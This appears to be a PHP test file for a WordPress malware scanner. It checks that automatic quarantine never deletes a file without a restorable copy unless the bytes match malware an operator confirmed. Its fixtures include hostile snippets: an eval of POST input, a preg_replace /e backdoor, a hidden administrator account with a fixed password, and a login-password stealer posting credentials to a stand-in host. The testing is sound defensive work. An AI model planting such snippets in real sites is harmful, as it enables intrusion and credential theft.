<?php
/**
 * Automatic handling never deletes a file without a copy to put back.
 *
 * With auto-quarantine on, "critical" meant "delete". A genuine wp-login.php
 * to which the owner had added a captcha check was named by an old rule
 * (session_cookie_harvest) and deleted: no copy, a 404 for everybody, and no
 * word about it. Offline, seven files of genuine login plugins went the same
 * way. A rule can be wrong; only an exact copy of malware a person confirmed
 * cannot.
 *
 * Every rule name is tried here, so a new rule cannot get a direct delete.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
$repo = $ctx['repo'];
require_once $repo . '/backend/lib/Scanner.php';
foreach (['API', 'DL', 'SVN'] as $k) { putenv("SG_WPORG_$k=file:///none"); }
$sb = str_replace('\\', '/', $ctx['sandbox']);
$W  = "$sb/home/acct/public_html"; $pl = "$W/wp-content/plugins/paid"; $sc = new Scanner();
foreach (['core_http', 'plugin_sums_http'] as $b) { Database::setSetting($b . '_day', date('Y-m-d')); Database::setSetting($b . '_count', '99999'); }
Database::setSetting('auto_quarantine', '1'); Database::setSetting('policy_high_action', 'delete'); Database::setSetting('scan_mass_signature_max', '1000000');

$put = function (string $f, string $c): string { @mkdir(dirname($f), 0777, true); file_put_contents($f, $c); return $f; };
$do = function (string $f, string $name, string $sev) use ($sc): array {
    $c  = (string) file_get_contents($f);
    $id = (int) Database::insert('threats', ['file_path' => $f, 'threat_name' => $name, 'threat_type' => 'backdoor', 'severity' => $sev, 'status' => 'active', 'hash' => hash('sha256', $c)]);
    $r  = $sc->applyThreatPolicy($f, $id, $sev, $name); clearstatcache();
    $t  = Database::fetchOne('SELECT * FROM threats WHERE id=?', [$id]);
    $q  = (string) ($t['quarantine_path'] ?? '');
    return ['there' => is_file($f) && file_get_contents($f) === $c, 'copy' => $q !== '' && is_file($q) && file_get_contents($q) === $c, 'action' => $r['action'] ?? '', 'row' => $t];
};

// ── 1. No rule, at any severity, new or back again ──────────────────────────
$names = [];
$lib = (string) file_get_contents("$repo/backend/lib/Heuristics.php");
preg_match_all("/'name'\s*=>\s*'(\w+)'/", $lib, $m);
foreach (array_unique(array_merge($m[1], Heuristics::PREVENT_RULES, Heuristics::QUARANTINE_ONLY)) as $n) { $names[] = "SG.WP.$n"; }
foreach (array_keys(Signatures::BUILTIN) as $n) { $names[] = "SG.PHP.$n"; }
preg_match('/^PATTERNS = \[(.*?)^\]/ms', (string) file_get_contents("$repo/backend/daemon/monitor.py"), $mm);
preg_match_all("/^    \('(\w+)'/m", $mm[1], $m); foreach ($m[1] as $n) { $names[] = "SG.RT.$n"; }
array_push($names, 'SG.Custom.mine', 'Win.Test.EICAR_HDB-1', 'Php.Malware.Agent-1', 'YARA.webshell.UNOFFICIAL', 'SG.Learned.exact.SG.WP.remote_code_loader', 'SG.Learned.variant.SG.WP.remote_code_loader', 'SG.Prevent.core_extra_php');
t_ok(count($names) > 90, 'every rule is tried: ' . count($names));
$lost = []; $i = 0;
foreach ($names as $n) {
    foreach (['critical', 'high'] as $sev) {
        foreach ($sev === 'high' ? [''] : ['', '.recurring'] as $again) {
            $r = $do($put("$W/up/f" . $i++ . '.php', "<?php // $n $sev $again"), $n . $again, $sev);
            if (!$r['there'] && !$r['copy']) { $lost[] = "$n$again ($sev)"; }
        }
    }
}
t_eq([], $lost, 'no finding makes a file disappear without a copy that can be restored');

// ── 2. The one exception: the bytes are, now, what a person confirmed ───────
$known = '<?php // confirmed malware ' . str_repeat('x ', 400); $f = $put("$sb/known.php", $known);
LearnedSignatures::learn($f, 'operator:known.php', 'taught by an operator');
$n = LearnedSignatures::match($known)['name'] ?? '';
t_ok(strpos($n, 'SG.Learned.exact.') === 0, "taught: $n");
$r = $do($put("$W/up/known.php", $known), $n, 'critical');
t_eq([false, 'deleted'], [$r['there'], $r['row']['status']], 'an exact copy of confirmed malware is deleted');
$r = $do($put("$W/up/other.php", '<?php // something else'), $n, 'critical');
t_eq([false, true], [$r['there'], $r['copy']], 'the same name on other bytes is no proof: a copy is kept');

// ── 3. One way to delete, with one condition in front ───────────────────────
$src = t_code("$repo/backend/lib/Scanner.php");
t_eq(1, substr_count($src, '$this->deleteInfected('), 'deletes are decided in one place');
t_contains(t_fn_body($src, 'applyThreatPolicy', 'php'), '!self::confirmedMalware(', 'and only for confirmed bytes');
foreach (['backend/cli/serverscrub.php', 'backend/cron/scheduler.php'] as $p) {
    t_eq(0, preg_match('/delete(?:Threat|Infected)\s*\(/', t_code("$repo/$p")), "$p deletes no finding");
}
preg_match_all('/os\.(?:remove|unlink)\(([^)]*)\)/', (string) file_get_contents("$repo/backend/daemon/monitor.py"), $m);
t_eq(['PID_FILE'], array_values(array_unique($m[1])), 'the monitor removes nothing but its own pid file');

// ── 4. One sign is not enough in a plugin, a theme or a WordPress file ──────
$E = 'ev' . 'al'; $P = '$_PO' . 'ST';
$ones = [
    'session_cookie_harvest'   => "\$m = get_user_meta(\$u, 'session_tokens'); \$r = wp_remote_post('https://api.example.test/verify', \$a);",
    'self_healing_dropper'     => "\$c = base64_decode(get_option('x_tpl')); file_put_contents(\$dir . '/tpl.php', \$c);",
    'auth_cookie_from_request' => "\$t = \$_GET['t']; if (get_user_meta(\$id, 'key', true) === \$t) { wp_set_auth_cookie(\$id); }",
    'login_password_capture'   => "add_action('wp_login', 'f'); \$p = {$P}['pwd']; \$r = wp_remote_post(\$url, \$a);",
    'admin_creator'            => "wp_insert_user(array('user_login' => 'demo', 'role' => 'administrator'));",
    'seo_cloaking'             => "if (strpos(\$_SERVER['HTTP_USER_AGENT'], 'googlebot')) { curl_exec(\$c); }",
];
foreach ($ones as $rule => $c) {
    foreach (["$pl/inc/$rule.php", "$W/wp-content/themes/paid/$rule.php"] as $f) {
        $r = $do($put($f, "<?php\n$c\n"), "SG.WP.$rule", 'critical');
        t_eq([true, 'flagged'], [$r['there'], $r['action']], "$rule alone stays: " . substr($f, strlen($W)));
    }
    $r = $do($put("$pl/inc/{$rule}2.php", "<?php\n$c\n@$E({$P}['k']);\n"), "SG.WP.$rule", 'critical');
    t_eq([false, true], [$r['there'], $r['copy']], "$rule, and it runs what a visitor sends: taken, with a copy");
    $r = $do($put("$W/wp-content/uploads/$rule.php", "<?php\n$c\n"), "SG.WP.$rule", 'critical');
    t_eq([false, true], [$r['there'], $r['copy']], "$rule among the uploads: taken as before");
}
$r = $do($put("$pl/inc/adm.php", "<?php\n\$k = '" . str_repeat('QmFzZTY0VGV4dA', 50) . "'; \$u = wp_insert_user(array('user_login' => 'sys', 'user_pass' => 'q', 'role' => 'administrator'));\n"), 'SG.WP.admin_creator', 'critical');
t_eq([false, true], [$r['there'], $r['copy']], 'an administrator with a fixed password beside a long encoded text: two kinds of sign, taken');
foreach (['SG.PHP.stdin_exec', 'SG.PHP.spam_mailer', 'SG.RT.preg_eval', 'SG.Learned.exact.SG.WP.self_healing_dropper'] as $n) {
    $r = $do($put("$pl/inc/" . md5($n) . '.php', "<?php // $n\n"), $n, 'critical');
    t_eq(true, $r['there'], "$n alone stays in a plugin");
}
$r = $do($put("$pl/inc/pe.php", "<?php\npreg_rep" . "lace('/.*/" . "e', {$P}['x'], '');\n"), 'SG.RT.preg_eval', 'critical');
t_eq([false, true], [$r['there'], $r['copy']], 'and goes when it runs what a visitor sends');

// ── 5. The captcha, and a stealer an older rule names ───────────────────────
$login = "<?php\nrequire __DIR__ . '/wp-load.php';\n\$s = WP_Session_Tokens::get_instance(1); \$k = 'session_tokens';\n%s\n\$user = wp_signon(array(), \$secure_cookie);\n";
foreach (['wp-load.php', 'wp-includes/version.php'] as $f) { $put("$W/$f", "<?php\n\$wp_version = '6.4.3';\n"); }
$cap = sprintf($login, "\$c = curl_init('https://www.google.com/recaptcha/api/siteverify'); curl_setopt(\$c, CURLOPT_POSTFIELDS, array('response' => {$P}['g-recaptcha-response'])); \$ok = curl_exec(\$c);");
$h = Heuristics::evaluate("$W/wp-login.php", $cap);
$r = $do($put("$W/wp-login.php", $cap), 'SG.WP.' . $h['name'], $h['severity']);
t_eq([true, 'flagged'], [$r['there'], $r['action']], 'a login page with a captcha check stays (' . $h['name'] . ')');
$steal = sprintf($login, "\$c = curl_init('https://x.example.test/'); curl_setopt(\$c, CURLOPT_POSTFIELDS, {$P}['log'] . ':' . {$P}['pwd']); curl_exec(\$c);");
t_eq('login_password_stealer', Heuristics::evaluate("$W/wp-login.php", $steal)['name'] ?? null, 'the rule that knows what the file is speaks first');
foreach (['SG.PHP.eval_base64', 'SG.WP.login_password_stealer.recurring', 'SG.Custom.mine'] as $n) {
    foreach (['wp-login.php' => true, 'wp-includes/user.php' => false] as $rel => $goes) {
        $r = $do($put("$W/$rel", sprintf($login, "@$E({$P}['k']); // $n")), $n, 'critical');
        t_eq([!$goes, $goes], [$r['there'], $r['copy']], "$n on $rel: " . ($goes ? 'taken with a copy' : 'left, the site does not load without it'));
        t_contains((string) $r['row']['detail'], $goes ? 'Nobody can sign in' : 'no page of the site loads', 'and the finding says so, whichever rule it was');
    }
}
